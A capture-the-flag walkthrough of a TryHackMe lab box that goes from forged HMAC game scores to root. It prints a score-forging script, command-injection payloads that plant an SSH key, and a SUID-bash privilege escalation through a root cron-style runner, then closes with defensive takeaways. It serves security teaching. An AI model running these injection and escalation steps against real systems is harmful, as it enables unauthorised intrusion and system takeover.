# SQ1: The Unwinnable Game

> Part of the Advent of Cyber 2026 Sidequest writeup series by Spark.Cakes. Flags, credentials and instance identifiers are redacted.

**TryHackMe — Advent of Cyber 2026, Side Quest 1 · Cypher Creek · Boot2Root**

| | |
|---|---|
| **Target** | `<target>` |
| **Services** | SSH (22), ransom portal (31337, Flask/Werkzeug) |
| **Flags** | 5 / 5 captured (values redacted in this version) |
| **Final result** | Root shell, all five flags recovered |

> Instance-specific addresses, credentials, secrets and flag values are
> redacted in this version. Where a value matters, the text says where it
> was found instead of printing it.

## Contents

- [At a glance](#at-a-glance)
- [Prologue — a game rigged from the start](#prologue--a-game-rigged-from-the-start)
- [0. First contact](#0-first-contact)
- [Flag 1 — Sign your own victory](#flag-1--sign-your-own-victory)
- [Flag 2 — The recovery form talks to a shell](#flag-2--the-recovery-form-talks-to-a-shell)
- [Flag 3 — Reading over the relay's shoulder](#flag-3--reading-over-the-relays-shoulder)
- [Flag 4 — A password with no randomness in it](#flag-4--a-password-with-no-randomness-in-it)
- [Flag 5 — Root does the chores](#flag-5--root-does-the-chores)
- [Closing thoughts](#closing-thoughts)
- [Defensive takeaways](#defensive-takeaways)
- [Flag summary](#flag-summary)

## At a glance

| # | Flag | Where it lives | The step that got us there |
|---:|---|---|---|
| 1 | `THM{████████████████████████}` | The portal vault | HMAC secret shipped in client-side JavaScript → forged winning score |
| 2 | `THM{████████████████████████}` | `~/user.txt` — user `relay` | OS command injection in the recovery form → SSH key planted |
| 3 | `THM{████████████████████████}` | `/opt/cypher-stream/flag_enum.txt` | Local enumeration: shell history + a scoped filename search |
| 4 | `THM{████████████████████████}` | `~/operator.txt` — user `operator` | Deterministic password derivation in `keygen.py` → `su operator` |
| 5 | `THM{████████████████████████}` | `/root/root.txt` | Root maintenance runner executes operator-owned scripts → SUID bash |

The chain in one line:

> client-side HMAC secret → forged score → vault → command injection in
> the recovery form → SSH as `relay` → history and source comments point
> at `/opt/cypher-stream` → deterministic operator password → `operator`
> → root runner executes whatever operator drops in a folder → root.

## Prologue — a game rigged from the start

Cypher Creek has spent years paying a ransom it cannot afford, and the
town square holds the supposed way out: a reaction game on a public
portal. Beat the Yeti, claim the prize, get the town's files back.
Nobody has ever beaten it.

That is the first clue, and it is not subtle. A game that nobody can win
is not a challenge, it is a lock wearing a costume. The room's own
framing says as much: the way in is not faster clicking, it is refusing
to play by the rules the portal hands you.

So the plan writes itself. Do not play the game. Read it.

## 0. First contact

A full TCP scan keeps the picture small:

```bash
nmap -sC -sV -p- --min-rate 2000 -oN scan.txt <target>
```

Two doors answer:

| Port | Service | First impression |
|---:|---|---|
| 22 | OpenSSH 9.6p1 | Useless without credentials — for now |
| 31337 | Werkzeug / Flask portal | The whole room, most likely |

Port 31337 is where everything will happen. A Flask app means signed
session cookies and, very often, logic that lives where the visitor can
read it. Both of those turn out to matter.

## Flag 1 — Sign your own victory

The portal game is a 3×3 whack-a-mole: a Yeti pops up, you click it
before it disappears. Before touching it, pull the page and its script
and read the rules as written, not as presented:

```bash
curl -s http://<target>:31337/
curl -s http://<target>:31337/static/game.js
```

Two details in `game.js` end the game before it starts:

1. **The clock is rigged.** Each round's reaction window shrinks
   geometrically — `1000ms × 0.75^(round-1)`. Somewhere around round 17
   the window is roughly ten milliseconds. No human clicks that fast.
   The game is not hard; it is arithmetic with a foregone conclusion.

2. **The score is signed in the browser.** When a run ends, the page
   computes an HMAC-SHA256 over the score using a key hard-coded in the
   JavaScript, then posts `{score, sig}` to `/api/score`. The server
   checks the signature and trusts the result.

A signing key that ships to every visitor signs nothing. Anyone can
read the key out of the script and produce a perfectly valid signature
for a score they never earned. The server cannot tell the difference,
because cryptographically there is none.

So skip the clicking entirely and talk to the API like the page does:

```python
import hashlib
import hmac

import requests

URL = "http://<target>:31337"
SECRET = b"<secret-from-game.js>"   # read it out of the shipped script

session = requests.Session()
session.get(URL)                    # pick up the session cookie

for score in (10, 50, 100, 500, 1000, 5000, 10000):
    sig = hmac.new(SECRET, str(score).encode(), hashlib.sha256).hexdigest()
    r = session.post(f"{URL}/api/score", json={"score": score, "sig": sig})
    if r.ok and r.json().get("won"):
        print(session.get(f"{URL}/vault").text)
        break
```

One detail carries the whole trick: the "you won" state lives in the
Flask session cookie, so the score submission and the vault visit have
to share one session. Reuse the same `requests.Session()` and `/vault`
opens like you earned it.

The vault holds **Flag 1** — and, more usefully, the next surface: a
file recovery form that promises to pull a household's files back out of
the stream.

## Flag 2 — The recovery form talks to a shell

The recovery form takes a household name and posts it to `/api/recover`.
Anywhere a web form turns a name into a file lookup, it is worth asking
whether that name is pasted into a shell command. Probe it with the
usual separators:

```text
creekside_inn;id
creekside_inn|id
creekside_inn&&id
```

All three come back with `uid=1001(relay)` appended to the normal
output. The input is reaching a shell, unsanitised, and the shell runs
as the user `relay`. (Command substitution with `$(...)` or backticks
gets swallowed into the search string instead of executing separately,
so stick with `;`, `|` or `&&`.)

Command injection through a web form is a foothold, but a fragile one.
The clean move is to convert it into proper SSH access: generate a key
pair, use the injection once to plant the public key in relay's
`authorized_keys`, and log in like a person.

```bash
ssh-keygen -t ed25519 -f relay_key -N ''

# value injected into the household field:
x;mkdir -p $HOME/.ssh;echo '<contents of relay_key.pub>' >> $HOME/.ssh/authorized_keys;chmod 700 $HOME/.ssh;chmod 600 $HOME/.ssh/authorized_keys

ssh -i relay_key relay@<target>
```

That is a stable shell as **relay**, and **Flag 2** is sitting in the
home directory in `user.txt`.

## Flag 3 — Reading over the relay's shoulder

No exploit needed for the next step — just enumeration, and the box has
been keeping notes on itself.

Relay's shell history is the map. It references `/opt/cypher-stream`, a
`keygen.py`, an enumeration flag file, and an `su operator` — which is
the room quietly telling you where the next two flags live. A scoped
filename search confirms the flag's location without crawling the whole
filesystem:

```bash
cat ~/.bash_history
timeout 30 find /home /opt /srv /var/www /tmp -iname '*flag*' 2>/dev/null
```

**Flag 3** is in `/opt/cypher-stream/flag_enum.txt`. Its message points
at the obvious next move: read the code in that directory, comments
included. The comments turn out to be the most honest part of the box.

## Flag 4 — A password with no randomness in it

Inside `/opt/cypher-stream` sits `keygen.py`, the script that rotates
the **operator** account's password. Read it before running anything:

```python
# simplified from keygen.py — values redacted
digest = sha256(hostname + FIXED_ROTATION_SALT)
operator_password = <derived from digest>
```

That is the whole scheme. No random source, no stored state, no
per-rotation entropy: the password is a pure function of the hostname
and a salt that is hard-coded in the source. Same host, same salt, same
password, forever. A comment in the script even warns that the salt
must never be committed publicly — in the file where the salt is
committed.

Anyone who can read the script can recompute the password. In fact you
do not even need to recompute it: the script prints it when run.

```bash
cd /opt/cypher-stream
python3 keygen.py   # prints the current operator password
su operator         # enter it
```

Lateral move complete. **Flag 4** is in operator's home directory, in
`operator.txt`.

## Flag 5 — Root does the chores

Operator has no sudo. That looks like a dead end until you look at what
is already running. A process listing shows a root-owned job,
`relay-maintenance-runner.py`, and reading it explains the final step.
On a short loop, running **as root**, it executes every regular file
owned by operator inside `/home/operator/maintenance/` — then deletes
it:

```python
# the runner's logic, simplified
for file in /home/operator/maintenance/*:
    if file.owner == operator:
        subprocess.run(["/bin/bash", file])   # as root
```

The trust boundary here is ownership, and ownership is exactly what the
attacker controls. Operator can write to that directory, so operator
decides what root runs next. Drop in a task that leaves behind a
root-owned SUID copy of bash, wait one cycle, and pick it up:

```bash
mkdir -p ~/maintenance

cat > ~/maintenance/task.sh <<'EOF'
cp /bin/bash /tmp/rootbash
chmod 4755 /tmp/rootbash
EOF

sleep 8            # let the runner's next pass pick it up
/tmp/rootbash -p   # euid=0 — root shell
```

With `euid=0`, `/root` opens. **Flag 5** is in `root.txt`, and a
`callback.conf` beside it names the hand behind the ransom: the Bandit
Yeti, exactly as the Sheriff suspected. The game, the portal, the
relay — one operation, run from the top of the mountain.

Clean up after yourself: `rm /tmp/rootbash`.

## Closing thoughts

SQ1 is a gentle opener with a clear thesis: every step is a trust
decision made in the wrong place. The browser was trusted to sign its
own score. A form field was trusted to stay a name instead of becoming
a command. A password was trusted to be secret because its recipe was
obscure, when the recipe was sitting in a readable file. And root
trusted a folder because of who owned the files in it, never asking who
wrote them.

None of these needed a wordlist, a brute-force run or an exotic bug.
The box tells you everything — in its JavaScript, its history file, its
comments — as long as you read before you click. Fitting, for a game
whose only winning move was to stop playing it.

## Defensive takeaways

- **Never let the client sign its own result.** Scores, prices and game
  state signed in the browser are attacker-controlled. Keep the secret
  — and the verdict — on the server.
- **Never build shell commands out of user input.** Use parameterised
  library calls or strict allow-lists. A name field should never be able
  to become a command.
- **Derived is not random.** A password computed from a hostname plus a
  hard-coded salt can be reproduced by anyone who reads the code.
  Secrets need real entropy and proper storage.
- **Ownership is not authorisation.** A privileged job that executes
  files a lower-privileged user can write is a standing invitation to
  root. Validate content and provenance, or do not execute at all.
- **History files and comments are documentation for attackers too.**
  Scrub operational notes from production accounts, and treat source
  comments about secrets as a sign the secret is already exposed.

## Flag summary

| # | Flag | Obtained via |
|---:|---|---|
| 1 | `THM{████████████████████████}` | Forged HMAC-signed score → portal vault |
| 2 | `THM{████████████████████████}` | Command injection in `/api/recover` → SSH as `relay` |
| 3 | `THM{████████████████████████}` | Enumeration: `~/.bash_history` → `/opt/cypher-stream/flag_enum.txt` |
| 4 | `THM{████████████████████████}` | Deterministic password from `keygen.py` → `su operator` |
| 5 | `THM{████████████████████████}` | Root maintenance runner → SUID bash → `/root/root.txt` |

All five flags recovered, root achieved, and the unwinnable game beaten
the only way it could be: by not playing it.
